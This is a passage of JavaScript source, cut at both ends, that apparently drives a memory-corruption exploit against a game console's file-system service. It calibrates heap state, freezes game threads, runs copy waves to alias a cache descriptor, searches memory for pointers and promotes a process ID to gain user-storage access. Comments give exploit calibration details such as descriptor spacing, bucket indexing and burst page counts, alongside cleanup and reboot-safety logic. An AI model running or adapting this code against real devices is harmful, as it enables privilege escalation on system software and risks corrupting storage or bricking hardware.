        prePinGroups: handles.prePinGroups || [],
        pktBuf: ctx.pktBuf,
        retainedEndpointActive: retired.addressCopy.retainedEndpointActive,
        domainSession: handles.domainSession,
        extentTriggerHandle: handles.extentTriggerHandle,
        extraStorages: handles.extraStorages,
        pinHandle: handles.pinHandle,
        rootClones: handles.rootClones,
        rootSession: handles.rootSession,
        saveClones: handles.saveClones,
        savedHandle: handles.savedHandle,
        storageHandle: handles.storageHandle,
        temporaryHandle: 0,
        triggerHandle: handles.triggerHandle,
        workerStateSafe: retired.workerStateSafe
    });

    if (isVerboseLogging()) {
        await verboseLog(formatCleanupResult(cleanup, retired.workerStateSafe));
    }

    recordCleanupState(attemptState, {retired, cleanup},
                       retired.workerStateSafe,
                       Boolean(retired.addressCopy?.candidateCacheNeedsRetirement));
}

// ----- Stop-and-cleanup orchestration -----

/**
 * The guarded cleanup every failure path runs through. It retires the candidate
 * cache while a handle is still open, deletes `save:/hole`, closes the remaining
 * handles, and records the verdict on the attempt.
 */
async function stopWithCleanup(ctx, {
    reason,
    addressCopy = null,
    candidateCacheNeedsRetirement = false,
    workerStateSafe = true,
    domainSession = null
}) {
    const {attemptState, helpers, handles, scratch} = ctx;

    ctx.cleanupAttempted = true;
    await beginCleanupLog(attemptState);

    /*
     * A worker may still hold its buffers when cleanup throws, so the allocation
     * scope stays alive until the guarded fallback cleanup has finished.
     */
    attemptState.workersQuiesced = false;

    await logMilestone("Stopping reason: " + reason);

    const requestedAddressCopy = addressCopy || ctx.addressCopy;
    const retirementRequested = candidateCacheNeedsRetirement ||
        attemptState.candidateCacheRetirementRequired;

    let retired = {
        addressCopy: requestedAddressCopy,
        candidateHandle: handles?.candidateHandle || 0,
        candidateCacheRetired: Boolean(requestedAddressCopy?.candidateCacheRetired),
        workerStateSafe: Boolean(workerStateSafe),
        workersQuiesced: Boolean(workerStateSafe)
    };

    if (retired.candidateHandle) {
        retired = await retireCandidateCacheAndClose({
            helpers, addressCopy: requestedAddressCopy,
            candidateCacheNeedsRetirement: retirementRequested ||
                Boolean(requestedAddressCopy?.candidateCacheNeedsRetirement),
            candidateHandle: retired.candidateHandle,
            rootSession: handles?.rootSession || 0,
            retireRetainedEndpoint: null,
            workerStateSafe: Boolean(workerStateSafe)
        });

        if (isVerboseLogging()) {
            await verboseLog(formatRetirementResult(retired));
        }
    }

    const finalAddressCopy = retired.addressCopy || requestedAddressCopy || {};
    const finalWorkerStateSafe = Boolean(retired.workerStateSafe ?? workerStateSafe);

    const cleanup = await cleanupScratchAndHandles({
        SCRATCH_DIR: scratch?.SCRATCH_DIR,
        auxiliaryStorageHandle: handles?.auxiliaryStorageHandle || 0,
        candidateCacheNeedsRetirement: retirementRequested ||
            Boolean(finalAddressCopy.candidateCacheNeedsRetirement),
        candidateCacheRetired: Boolean(retired.candidateCacheRetired ||
            finalAddressCopy.candidateCacheRetired),
        prePinGroups: handles?.prePinGroups || [],
        pktBuf: ctx.pktBuf,
        retainedEndpointActive: Boolean(finalAddressCopy.retainedEndpointActive),
        domainSession: domainSession || handles?.domainSession || null,
        extentTriggerHandle: handles?.extentTriggerHandle || 0,
        extraStorages: handles?.extraStorages || [],
        pinHandle: handles?.pinHandle || 0,
        rootClones: handles?.rootClones || [],
        rootSession: handles?.rootSession || 0,
        saveClones: handles?.saveClones || [],
        savedHandle: handles?.savedHandle || 0,
        storageHandle: handles?.storageHandle || 0,
        temporaryHandle: getTemporaryHandleForCleanup(handles),
        triggerHandle: handles?.triggerHandle || 0,
        workerStateSafe: finalWorkerStateSafe
    });

    if (isVerboseLogging()) {
        await verboseLog(formatCleanupResult(cleanup, finalWorkerStateSafe));
    }

    recordCleanupState(attemptState, {retired, cleanup}, workerStateSafe,
                       Boolean(retirementRequested ||
            addressCopy?.candidateCacheNeedsRetirement));
}

// ----- Pipeline state helpers -----

/**
 * Everything a single attempt builds, named once. `handles` is filled in place
 * instead of being rebuilt with a spread, so every phase sees the same object.
 */
function createAttemptContext({attemptState, config, helpers, runControl}) {
    return {
        address: null,
        addressCopy: null,
        alias: null,
        attemptState,
        buffers: null,
        candidate: null,
        cleanupAttempted: false,
        config,
        handles: {},
        heapBaseline: null,
        helpers,
        packets: null,
        pktBuf: 0,
        promotion: null,
        rawScheduling: null,
        release: null,
        renamePathBuffers: null,
        runControl,
        scratch: null,
        waves: null,
        workerStateSafe: true
    };
}

async function logHeapBaseline(heapBaseline) {
    let counters = "unavailable";

    if (heapBaseline) {
        counters = heapBaseline.map(value => value.toString(16)).join(",");
    }

    /*
     * Counter 3 is the state fingerprint that predicts the release churn: 0x4000 to
     * 0x40000 aliased at every offset tried, 0xb8000 returned almost no cache hold and
     * never flipped. Counter 4 and 9 belong to the same buffer manager, so the line
     * carries all three; the full vector stays on the verbose line.
     */
    await log("Heap baseline: counter5=" + formatHeapCounter(heapCounterAt(heapBaseline, 5)) +
        " · state=" + formatHeapCounter(heapCounterAt(heapBaseline, 3)) +
        " · c4=" + formatHeapCounter(heapCounterAt(heapBaseline, 4)) +
        " · c9=" + formatHeapCounter(heapCounterAt(heapBaseline, 9)));

    if (isVerboseLogging()) {
        await verboseLog("Heap baseline counters: " + counters);
    }
}

/**
 * What the tick calibration found. The rate is a build property that every microsecond gate
 * depends on, so a run that adopted a measured value and a run that kept the built-in one must
 * not read the same in a log weeks later.
 */
function formatTickCalibration(calibration) {
    const rate = formatTickHz(calibration.hz);
    const previous = formatTickHz(calibration.previousHz);
    const span = Math.round(calibration.sleepNs / 1000000) + " ms";

    if (!calibration.ok) {
        const reading = calibration.ticks > 0
            ? "read " + rate + " over " + span
            : "counted no tick over " + span;

        return "Tick frequency: the calibration " + reading +
            ", outside the plausible range; keeping the built-in " + previous + ".";
    }

    if (!calibration.adopted) {
        return "Tick frequency: measured " + rate + " over " + span +
            ", within " + Math.round(TICK_CALIBRATION_KEEP_WITHIN * 100) +
            "% of the built-in " + previous + "; timing keeps the built-in.";
    }

    return "Tick frequency: measured " + rate + " over " + span +
        " (shortest of " + calibration.samples + "), replacing the built-in " + previous +
        "; the timing gates now use the measured rate.";
}

/**
 * What this run is for, printed before the first wave in verbose mode. Two lines: the name the log
 * will carry, then the settings that change what a log means when it is read weeks later.
 */
function formatRunContext(config) {
    const mode = "direct alias";
    const stops = "PID 1 promotion";

    let intent = config.RUN_INTENT;

    if (!intent) {
        intent = "unnamed " + mode + " run up to the " + stops;
    }

    const settings = [
        "mode=" + mode,
        "stops after=" + stops,
        /* The marker follows the shot: every attempt resolves its aim from the ladder rung. */
        "offset=from-shot",
        "alias=0x" + config.ALIAS_OFFSET.toString(16)
    ];

    settings.push("warmup=0");
    settings.push("trigger=" + Math.round(DEFAULT_TRIGGER_DELAY_NS / 1000) + "µs");

    if (Array.isArray(config.MARKER_OFFSET_SCHEDULE) && config.MARKER_OFFSET_SCHEDULE.length) {
        settings.push("markers=" + config.MARKER_OFFSET_SCHEDULE
            .map((offset) => "0x" + Number(offset).toString(16)).join(","));
    }

    let pinMode = config.DIRECT_PIN_IN_WAVE ? "wave" : "sequential";

    settings.push("pin=" + pinMode);
    settings.push("pin-arm=" + (config.PIN_PHASE || "base"));
    settings.push("path-spares=" + (config.PATH_SPARE_PHASE || "base"));

    settings.push("shot=ladder · confirm-shorts=" + config.LADDER_CONFIRM_SHORTS +
        " · rung climbs on a proven short");

    if (Number.isInteger(config.HIT_REPLAY_ATTEMPTS) && config.HIT_REPLAY_ATTEMPTS > 0) {
        settings.push("hit-replay=" + config.HIT_REPLAY_ATTEMPTS);
    }

    if (Number.isInteger(config.BLIND_RESWEEP_ATTEMPTS) && config.BLIND_RESWEEP_ATTEMPTS > 0) {
        settings.push("blind-resweep=" + config.BLIND_RESWEEP_ATTEMPTS);
    }

    if (Array.isArray(config.guardDelays) && config.guardDelays.length) {
        settings.push("guards=" + config.guardDelays
            .map((delay) => Math.round(Number(delay) / 1000) + "µs").join(","));
    }

    if (config.REGIME_GATE_ENABLED === true && Number.isInteger(config.REGIME_TARGET_C3)) {
        const maxCycles = Number.isInteger(config.REGIME_DRAIN_MAX_CYCLES)
            ? config.REGIME_DRAIN_MAX_CYCLES : 0;

        settings.push("regime-gate=target 0x" + config.REGIME_TARGET_C3.toString(16) +
            " · max " + maxCycles + " cycles");
    } else {
        settings.push("regime-gate=off");
    }

    return ["Run: " + intent, "Settings: " + settings.join(" · ")];
}

/** Name the candidate storage verdict in one place, so callers stop repeating the same three branches. */
function createCandidateStorageMessage(candidate) {
    /*
     * A pending in-wave read is not a missing candidate: the storage is open and the bytes
     * arrive inside the first copy wave, so the log has to say so instead of reporting an
     * unavailable storage on every deferred run.
     */
    const primePending = candidate?.candidateReadPending === true;

    if (!candidate?.candidateHandle || (!candidate?.primeHex && !primePending)) {
        const reason = candidate?.failureReason
            ? " (" + candidate.failureReason.replace(/-/g, " ") + ")" : "";

        return "Candidate storage is unavailable" + reason + ".";
    }

    if (primePending) {
        return "Candidate storage is ready (read deferred to the first copy wave).";
    }

    if (candidate.failureReason) {
        return "Candidate storage verification failed (" +
            candidate.failureReason.replace(/-/g, " ") + ").";
    }

    return "Candidate storage is ready.";
}

/** Resources the address scan reads back, gathered once and passed to both the copy and the analysis bags. */
function buildAnalysisResources(ctx, aliasSource) {
    const {config, handles, packets, scratch, waves} = ctx;

    return {
        config, REQ: packets.REQ,
        clearPkt: packets.clearPkt,
        clearSendIndex: waves.clearSendIndex,
        gates: waves.gates,
        pinFirstWaveQualified: aliasSource.pinFirstWaveQualified === true,
        pinHandle: aliasSource.pinHandle || 0, pinPkt: packets.pinPkt,
        pinSendIndex: waves.pinSendIndex,
        pktBuf: ctx.pktBuf, prePkt: packets.prePkt,
        preSendIndex: waves.preSendIndex,
        rootSession: handles.rootSession,
        sendIndices: waves.sendIndices,
        canaryPath: scratch.canaryPath,
        savedHandle: handles.savedHandle,
        setupPath: scratch.setupPath, setupPkt: scratch.setupPkt
    };
}

/** Everything the copy waves need, plus the fields the address phases read later. */
function buildAddressCopy(ctx, aliasSource) {
    const {attemptState, config, handles, packets, scratch, waves} = ctx;
    /* The direct pin phase builds this bag before the candidate exists, and the
     * context starts that field as null, so a destructuring default is not enough. */
    const candidate = ctx.candidate || {};

    return stampAliasResults({
        config,
        markerOffset: attemptState.markerOffset,
        REQ: packets.REQ,
        dirtyFilePath: scratch.dirtyFilePath,
        dirtyWriteBuf: aliasSource.dirtyWriteBuf,
        dirtyWritePkt: aliasSource.dirtyWritePkt,
        gates: waves.gates, pinPkt: packets.pinPkt,
        pktBuf: ctx.pktBuf, rawScheduling: ctx.rawScheduling,
        rootSession: handles.rootSession,
        savedHandle: handles.savedHandle,
        sendIndices: waves.sendIndices,
        triggerHandle: handles.triggerHandle,
        waveData: waves.waveData,
        waveExtra: waves.waveExtra,
        workerResources: waves.workerResources,
        fragmentBufs: ctx.buffers.fragmentBufs,
        triggerBuf: ctx.buffers.triggerBuf,
        aliasControlHex: candidate.aliasControlHex,
        primeHex: candidate.primeHex,
        readbackBaselines: candidate.readbackBaselines,
        analysis: buildAnalysisResources(ctx, aliasSource)
    }, ctx.alias);
}

/**
 * Stamp the copy results into the bag the later phases read. Those fields start
 * empty because the bag is built before the copy waves run.
 */
function stampAliasResults(copy, alias) {
    copy.candidateCacheNeedsRetirement = Boolean(alias?.candidateCacheNeedsRetirement);
    copy.copyWavesTotal = alias?.copyWavesTotal || 0;
    copy.wavesJoined = alias?.wavesJoined || 0;
    copy.wavesStarted = alias?.wavesStarted || 0;
    copy.workerStateSafe = alias?.workerStateSafe === true;

    /*
     * In in-wave mode the prime bytes only exist after the first copy wave, while the bag is
     * built before it. Cleanup reads them from here to decide whether the candidate cache can
     * be verified or has to stay untouched, so an empty copy.primeHex would leave the handles
     * open on every bench stop.
     */
    if (alias?.primeHex) {
        copy.primeHex = alias.primeHex;
    }

    return copy;
}

/** Compare the heap counter against the attempt baseline. When it moves, the alias almost certainly landed. */
async function logHeapStateBeforeAlias(ctx) {
    const counters = readAllocationCounters(ctx.handles.rootSession, ctx.pktBuf);
    const counter5 = counters ? counters[5] : null;

    let delta = null;

    if (counter5 !== null && ctx.heapBaseline) {
        delta = counter5 - ctx.heapBaseline[5];
    }

    ctx.attemptState.aliasEntryState = counters || null;

    if (isVerboseLogging()) {
        await logMilestone("Heap before memory alias: counter5=" + formatHeapCounter(counter5) +
            "; delta-vs-attempt-start=" + formatHeapDelta(delta) +
            "; state=" + formatHeapCounter(heapCounterAt(counters, 3)) +
            "; c4=" + formatHeapCounter(heapCounterAt(counters, 4)) +
            "; c9=" + formatHeapCounter(heapCounterAt(counters, 9)));
    }
}

/**
 * Pause the game's threads for the critical phase when the config asks for it.
 *
 * The freeze lands after the alias-entry counters are read and before the first copy wave, so the
 * gate that refuses a wide-open heap still measures a running game. The paused handles live on
 * the attempt state because cleanup runs from there and a thread left paused keeps its lock.
 */
async function applyThreadFreeze(ctx) {
    if (ctx.config.FREEZE_GAME_THREADS !== true) {
        return;
    }

    const freeze = freezeGameThreads();

    if (!freeze.ok) {
        await log("FREEZE: skipped (" + freeze.error + "); the game keeps running.");
        return;
    }

    ctx.attemptState.frozenThreads = freeze.paused;
    ctx.attemptState.threadFreezeNodes = freeze.nodes;

    const busyCount = freeze.refused.filter((entry) => isUnpausableActivityResult(entry.rc)).length;

    await log("FREEZE: " + freeze.paused.length + " of " + freeze.nodes + " game threads paused, " +
        freeze.refused.length + " refused (" + busyCount + " busy: the caller and the refractory worker) · " +
        "thaw after " + ctx.config.FREEZE_THAW_AFTER + ".");

    if (freeze.refused.length) {
        if (isVerboseLogging()) {
            await verboseLog("FREEZE refusals: " + freeze.refused.map((entry) =>
                "handle=0x" + entry.handle.toString(16) + "/prio=" + entry.priority + "/rc=0x" +
                entry.rc.toString(16)).join(" · "));
        }
    }
}

/**
 * Give back the class-2 pages the alias phase held.
 *
 * They stay held past the alias on purpose: the address-header copies that run during discovery
 * write into the same descriptor array and must see the geometry the marker offset was calibrated
 * on (ALIAS-46). Idempotent, and called from the attempt cleanup as well.
 */
async function releaseHeldClassPages(attemptState, reason) {
    const held = attemptState?.classPageBursts;

    if (!held || !Array.isArray(held.bursts) || !held.bursts.length) {
        return;
    }

    const released = releaseClassPageBursts(held.bursts, held.pktBuf);

    attemptState.classPageBursts = null;

    await log("CLASS PAGE: " + released.released + " held page(s) released after " + reason +
        (released.transports.some((transport) => transport !== 0)
            ? " · close=0x" + released.transports.map((code) => code.toString(16)).join(",") : "") + ".");
}

/**
 * Put every thread the freeze paused back to Runnable. Symmetry is mandatory and idempotent: the
 * attempt loop calls this from its cleanup path as well.
 */
async function thawThreadFreeze(attemptState, reason) {
    const paused = attemptState?.frozenThreads;

    if (!Array.isArray(paused) || !paused.length) {
        return;
    }

    attemptState.frozenThreads = null;

    const thaw = resumeGameThreads(paused);

    await log("THAW: " + thaw.resumed.length + " of " + paused.length + " game threads resumed after " +
        reason + (thaw.ok ? "." : "; " + thaw.failed.length + " refused."));

    if (!thaw.ok) {
        if (isVerboseLogging()) {
            await verboseLog("THAW refusals: " + thaw.failed.map((entry) =>
                "handle=0x" + entry.handle.toString(16) + "/rc=0x" + entry.rc.toString(16)).join(" · "));
        }
    }
}

function formatHeapDelta(delta) {
    if (delta === null) {
        return "unavailable";
    }

    if (delta < 0) {
        return "-0x" + (-delta).toString(16);
    }

    return "+0x" + delta.toString(16);
}

/**
 * Read the alias back through the candidate storage. A copy that reported
 * success but still reads back "original" or "displaced" is not usable at the
 * calibrated offset, so the attempt stops before memory discovery.
 */
async function confirmAliasReadback(ctx, alias) {
    if (!alias?.aliasInstalled) {
        return true;
    }

    const readback = ctx.helpers.inspectCandidateCacheAlias(ctx.handles.candidateHandle, {
        config: ctx.config,
        aliasControlHex: ctx.candidate.aliasControlHex,
        primeHex: ctx.candidate.primeHex,
        readbackBaselines: ctx.candidate.readbackBaselines
    });

    ctx.attemptState.aliasReadbackState = readback.state;
    ctx.attemptState.aliasReadbackMiss = readback.miss ?? null;
    ctx.attemptState.aliasLandingSlot = readback.slot ?? null;
    ctx.attemptState.aliasProbe = {afterCopy: readback.state};

    /* Normal mode prints the verdict alone; the verbose line keeps the bytes, slots and miss. */
    if (isVerboseLogging()) {
        await logMilestone(formatAliasReadbackDetails(readback, ctx.addressCopy?.markerOffset));
    } else {
        await logMilestone(formatAliasReadbackVerdict(readback));
    }

    if (readback.state === "aliased") {
        return true;
    }

    await logStorageAliasCrossRead(ctx);

    /*
     * The readback compares 16 bytes per block, so a copy that landed one descriptor away
     * reads back as `original` with every descriptor intact. Hunt the header through the
     * same handle before the attempt is retired: the offset it returns is the calibration
     * the readback cannot give, and a clean miss bounds the window that was searched.
     */
    const prefixProbe = ctx.helpers.findCacheAliasPrefix({
        blocks: ctx.config.ALIAS_READBACK_SLOTS,
        candidateHandle: ctx.handles.candidateHandle,
        config: ctx.config
    });

    ctx.attemptState.aliasPrefixProbe = prefixProbe;

    if (isVerboseLogging()) {
        await verboseLog(formatAliasPrefixProbe(prefixProbe));
    }

    await stopWithCleanup(ctx, {
        reason: "Cache copy waves completed, but candidate readback did not confirm the alias.",
        candidateCacheNeedsRetirement:
            Boolean(alias?.candidateCacheNeedsRetirement),
        workerStateSafe: alias?.workerStateSafe === true
    });
    return false;
}

/**
 * Re-read slot 0 of the cache array, one descriptor at a time.
 *
 * The alias lives in one descriptor of a ten-entry array indexed by `(offset >> 14) % 10`, so a
 * later read in the same bucket overwrites it, and a blind sweep looks exactly like a copy that
 * never landed. Read back at each step so the two stay distinguishable. Reading the same bucket
 * again cannot evict the entry it is watching.
 */
function probeAliasSlotZero(ctx) {
    const readback = ctx.helpers.inspectCandidateCacheAlias(ctx.handles.candidateHandle, {
        config: ctx.config,
        aliasControlHex: ctx.candidate.aliasControlHex,
        primeHex: ctx.candidate.primeHex,
        readbackBaselines: ctx.candidate.readbackBaselines,
        readbackSlots: 1
    });

    return readback?.state ?? "unavailable";
}

function formatAliasProbeLine(probe) {
    return "Alias probe: after-copy=" + (probe?.afterCopy ?? "not-run") +
        " · after-storages=" + (probe?.afterStorages ?? "not-run") +
        " · after-capture=" + (probe?.afterCapture ?? "not-run") + ".";
}

/**
 * Ask the ordinary storage handle what it sees at the alias offset. It owns a
 * separate cache entry, so this read distinguishes a candidate-entry alias from
 * a copy that changed a different entry.
 */
async function logStorageAliasCrossRead(ctx) {
    const cross = ctx.helpers.inspectStorageAliasCrossRead({
        config: ctx.config,
        storageHandle: ctx.handles.storageHandle,
        aliasControlHex: ctx.candidate.aliasControlHex,
        primeHex: ctx.candidate.primeHex
    });

    ctx.attemptState.storageAliasCrossRead = cross.state;

    if (isVerboseLogging()) {
        await verboseLog(formatAliasCrossReadDetails(cross));
    }
}

function formatAliasCrossReadDetails(cross) {
    return "Storage handle cross-read: state=" + cross.state +
        " · bytes=" + (cross.readbackHex || "unavailable") +
        (cross.detail ? " · " + cross.detail : "") + ".";
}

function formatReleaseSetupDetails(releaseSetup) {
    return releaseSetup.extraStorages.length + "/" +
        releaseSetup.expectedStorages + " storages prepared (attempted=" +
        releaseSetup.attemptedStorages + "; stopped=" +
        (releaseSetup.failureReason || "no") + ").";
}

function formatBaselineFailureDetails(baseline) {
    return "Snapshot details: read=" + formatCode(baseline?.readError) +
        "; prefixMatched=" + Boolean(baseline?.prefixMatches) +
        "; dataBytes=" + (baseline?.prevEnd || 0) + ").";
}

async function logPointerSearchVerdict(release) {
    if (!release?.ok) {
        await log("Memory search failed (" +
            (release?.stopReason || "unknown").replace(/-/g, " ") + ").");

        if (isVerboseLogging()) {
            await verboseLog("Memory search stopped: " +
                (release?.stopReason || "unknown") + ".");
        }

        return;
    }

    if (release.stopReason === "baseline-not-qualified") {
        await log("Memory search skipped because the snapshot was not verified.");
        return;
    }

    if (!release.pointerCandidates.length) {
        await log("No memory candidates were found.");

        if (isVerboseLogging()) {
            await verboseLog(formatMemorySearchDetails(release));
        }

        return;
    }

    await log("Memory candidates found.");

    if (isVerboseLogging()) {
        await verboseLog(formatMemoryCandidateSummary(release));
    }
}

/** Every field the promotion step reads has to be present and already proven. */
function hasVerifiedAddressPlan(address) {
    return Boolean(address?.ok &&
        address.addressReadVerified &&
        address.rootStageVerified &&
        address.verifiedIdentityTargets &&
        address.addressPlan &&
        address.domainSession);
}

function createAddressFailureMessage(address) {
    let reason = "required checks did not pass";

    if (address?.addressFailureReason) {
        reason = address.addressFailureReason.replace(/-/g, " ");
    }

    let detailText = "";

    if (typeof address?.addressFailureDetail === "string") {
        detailText = "; detail=" + address.addressFailureDetail.slice(0, 160);
    }

    return "Memory address not ready for promotion: " + reason +
        "; missing=" + listMissingAddressChecks(address).join(", ") +
        detailText + ".";
}

function listMissingAddressChecks(address) {
    const missingChecks = [];

    if (!address?.ok) {
        missingChecks.push("qualification result");
    }

    if (!address?.addressReadVerified) {
        missingChecks.push("address read");
    }

    if (!address?.rootStageVerified) {
        missingChecks.push("root identity");
    }

    if (!address?.verifiedIdentityTargets) {
        missingChecks.push("identity targets");
    }

    if (!address?.addressPlan) {
        missingChecks.push("address plan");
    }

    if (!address?.domainSession) {
        missingChecks.push("domain session");
    }

    return missingChecks;
}

function recordPromotionOutcome(attemptState, promotion) {
    const outcome = promotion?.promotionOutcome || {};

    attemptState.prePromotionVerified = outcome.prePromotionVerified === true;
    attemptState.permissionProven = Boolean(promotion?.promotionAttempted &&
        outcome.promoted === true &&
        outcome.openedUserFs === true &&
        outcome.listedUserRoot === true &&
        outcome.listTransport === 0 &&
        outcome.listResult === 0);
    attemptState.pidPromotionVerified = outcome.promoted === true;
    attemptState.promotionTestHandlesClosed = Boolean(outcome.contentFsHandleClosed !== false &&
        outcome.contentFsDomainObjectClosed !== false);
    attemptState.promotionRestored = promotion?.promotionRestored === true;
}

function createPermissionMessage(permissionProven) {
    if (permissionProven) {
        return "USER STORAGE ACCESS VERIFIED";
    }

    return "User storage access was not verified.";
}

/**
 * Name the burst count that produced the alias, on the closing line.
 *
 * A hit with `B` pages held needs `Z = B + 2` free pages under the descriptor array, so the count
 * on the line the operator reads is the one reading of the run size the payload gets.
 */
function formatBurstNote(attemptState) {
    const burst = attemptState?.burstPages;

    if (!Number.isSafeInteger(burst) || burst < 0) {
        return "";
    }

    return " (" + burst + (burst === 1 ? " burst)" : " bursts)");
}

// ----- Attempt support helpers -----

/** Initialize the result object that payload execution, cleanup and the retry policy all read. */
function createAttemptState() {
    return {
        markerOffset: null,
        markerSource: null,
        triggerDelayUs: null,
        aliasAttempted: false,
        aliasStepsCompleted: 0,
        aliasStepsExpected: 0,
        doseWaves: 0,
        doseFullWaves: 0,
        aliasFailureCause: null,
        frozenThreads: null,
        classPageBursts: null,
        threadFreezeNodes: 0,
        storageAliasCrossRead: null,
        pinWaves: 0,
        pinStateAfter: null,
        candidateOpenCounters: null,
        baselinesOpenCounters: null,
        copyWaves: 0,
        aliasReadbackState: null,
        aliasReadbackMiss: null,
        aliasLandingSlot: null,
        addressAttempted: false,
        addressQualified: false,
        addressFailureReason: null,
        searchBlind: false,
        replayIndex: 0,
        replayTotal: 0,
        shotRung: null,
        permissionProven: false,
        prePromotionVerified: false,
        stoppedByUser: false,
        pidPromotionVerified: false,
        promotionRestored: false,
        cleanupVerified: false,
        workerStateSafe: true,
        workersQuiesced: true,
        safeToRetry: false,
        memoryCleanupVerified: false,
        nativeMemory: null,
        promotionRetained: false,
        lightCleanupVerified: false,
        holeCleanupHandle: 0,
        holeAbsentVerified: false,
        holeCleanupVerified: false,
        primaryCleanupAttempted: false,
        primaryCommitVerified: false,
        primaryScratchCleanupVerified: false,
        primaryHandlesClosed: false,
        endpointRetirementVerified: false,
        cacheRetirementVerified: true,
        candidateCacheRetirementRequired: false,
        retainedEndpointActive: false,
        cleanupLogStarted: false
    };
}

/**
 * Release the tracked buffers only once the workers have stopped and no retained endpoint can
 * still read them.
 */
function releaseTrackedAttemptMemory(attemptState, tracker, trackingEnded) {
    let nativeMemory = {ok: false, attempted: tracker.length,
        callsCompleted: 0, errors: [], skipped: true};

    if (!attemptState.promotionRetained &&
        !attemptState.retainedEndpointActive &&
        attemptState.workersQuiesced && trackingEnded) {
        try {
            nativeMemory = {...freeTrackedAllocations(tracker), skipped: false};
        } catch (error) {
            nativeMemory = {ok: false, attempted: tracker.length,
                callsCompleted: 0, errors: [String(error)], skipped: false};
        }
    }

    attemptState.nativeMemory = nativeMemory;
    attemptState.memoryCleanupVerified = Boolean(trackingEnded && nativeMemory.ok);
    return nativeMemory;
}

async function logSafeRestartStatus(result) {
    if (!result?.safeToRetry) {
        return;
    }

    await logMilestone("STATE IS SAFE TO RESTART (no dirty entry remains) - a normal shutdown is not forced to a hard reboot, but the hard reboot remains the lowest-risk exit and is advised before the next run.");
}

async function beginCleanupLog(attemptState) {
    if (attemptState.cleanupLogStarted) {
        return;
    }

    attemptState.cleanupLogStarted = true;
    await log("Cleaning up...");
}

/** Forward the short progress lines the address phase asks for, and nothing else. */
function reportAddressProgress(message) {
    if (!isVerboseLogging() || typeof message !== "string") {
        return Promise.resolve();
    }

    const concisePrefix = "ADDRESS_SCAN:";

    if (message.startsWith(concisePrefix)) {
        return log(message.slice(concisePrefix.length).trim());
    }

    if (message.startsWith("FSP root capture and scan in progress:")) {
        return log(message.slice("FSP root capture and scan in progress:".length).trim());
    }

    return Promise.resolve();
}

/**
 * Fold the retirement and cleanup results into the attempt verdict. A negative
 * field means "not proven", which is why every check below stays strict.
 */
function recordCleanupState(attemptState, result, workerStateSafe,
                            candidateCacheNeedsRetirement) {
    const retired = result?.retired;
    const cleanup = result?.cleanup;

    const retirementVerified = Boolean(retired && retired.ok !== false &&
        !retired.failureReason && retired.candidateHandle === 0 &&
        (!candidateCacheNeedsRetirement || retired.candidateCacheRetired ||
            retired.addressCopy?.candidateCacheRetired));
    candidateCacheNeedsRetirement = Boolean(candidateCacheNeedsRetirement ||
        attemptState.candidateCacheRetirementRequired);
    const cacheRetirementVerified = Boolean(!candidateCacheNeedsRetirement ||
        retired?.candidateCacheRetired ||
        retired?.addressCopy?.candidateCacheRetired);

    attemptState.primaryCleanupAttempted = cleanup?.attempted === true;
    attemptState.primaryCommitVerified =
        cleanup?.commitTransport === 0 && cleanup?.commitResult === 0;
    attemptState.primaryScratchCleanupVerified =
        cleanup?.attempted === true &&
        cleanup?.deleteTransport === 0 && cleanup?.deleteResult === 0 &&
        cleanup?.commitTransport === 0 && cleanup?.commitResult === 0;
    attemptState.primaryHandlesClosed = Boolean(cleanup?.attempted === true &&
        cleanup.handlesClosed === cleanup.expectedHandles &&
        (cleanup.closeErrors || []).length === 0);
    attemptState.endpointRetirementVerified = retirementVerified;
    attemptState.cacheRetirementVerified = cacheRetirementVerified;
    attemptState.candidateCacheRetirementRequired =
        candidateCacheNeedsRetirement;
    attemptState.retainedEndpointActive = Boolean(retired?.addressCopy?.retainedEndpointActive);
    attemptState.workersQuiesced = Boolean(retired?.workersQuiesced ?? workerStateSafe);

    attemptState.workerStateSafe = Boolean(workerStateSafe === true &&
        retired?.workerStateSafe === true &&
        cleanup?.workerStateSafe === true);
    attemptState.cleanupVerified = Boolean(retirementVerified &&
        cleanup?.cleanupVerified === true && attemptState.workerStateSafe);

    attemptState.safeToRetry = false;
}

function formatRetryLimitSummary(attempt) {
    return "Stopped after " + attempt +
        " attempts; user storage access was not verified.";
}

function createAttemptStatusMessage(attemptState, executionError, trackingEnded) {
    if (attemptState.promotionRetained) {
        const cleanupComplete = attemptState.lightCleanupVerified &&
            attemptState.holeCleanupVerified && trackingEnded;

        if (cleanupComplete) {
            return "Temporary handles closed.\nfspSrv and candidate storage remain open.";
        }

        return "Cleanup incomplete.\nfspSrv and candidate storage remain open.";
    }

    if (attemptState.pidPromotionVerified) {
        const cleanupComplete = attemptState.cleanupVerified &&
            attemptState.holeCleanupVerified && trackingEnded &&
            attemptState.promotionTestHandlesClosed;

        if (cleanupComplete) {
            return "Promotion complete; temporary handles closed.\nPID fields remain promoted.";
        }

        return "Promotion complete, but cleanup incomplete.\nPID fields remain promoted.";
    }

    if (attemptState.prePromotionVerified && attemptState.safeToRetry) {
        return "Pre-promotion checks passed; no PID writes; User access untested. State is safe to retry.";
    }

    if (attemptState.safeToRetry) {
        return "STATE IS SAFE - continuing.";
    }

    if (isSafeToRestartAfterFailure(attemptState, executionError)) {

        /*
         * A clean cache entry avoids the dirty-flush hazard, but only a read through a fresh
         * storage handle shows that later callers no longer see the alias. The verdict grants a
         * permission, not a requirement: no known hazard forces the hard reboot now, but the hard
         * reboot bypasses the shutdown flush and the next run needs a fresh heap anyway.
         */
        return "STATE IS SAFE TO RESTART (no dirty entry remains) - a normal shutdown is not forced to a hard reboot, but the hard reboot remains the lowest-risk exit and is advised before the next run.";
    }

    if (attemptState.retainedEndpointActive &&
        !attemptState.cacheRetirementVerified) {
        return null;
    }

    /* No safe verdict covers this state, so keep the explicit recovery instruction. */
    return "STATE IS UNKNOWN - hard reboot now (hold Power for 15 seconds).";
}

// ----- Attempt message formatting -----

/**
 * Describe where the copy landed, and the buffer-to-array distance that follows from it.
 * The marker offset is the copy position, so a landing on descriptor `slot` means the
 * array sits `slot * 0x90` bytes before it: `d = markerOffset - slot * 0x90`.
 */
function formatLandingSuffix(readback, markerOffset) {
    if (!Number.isInteger(readback.slot) || readback.slot === 0) {
        return "";
    }

    const distance = Number.isSafeInteger(markerOffset)
        ? markerOffset - readback.slot * 0x90
        : null;
    let distanceSuffix = "";

    if (distance !== null) {
        distanceSuffix = " (d=" + (distance < 0
            ? "-0x" + (-distance).toString(16) : "0x" + distance.toString(16)) + ")";
    }

    return " at descriptor " + readback.slot + distanceSuffix;
}

/**
 * Summarise the scan for the verbose line: how many primed slots stayed intact, then
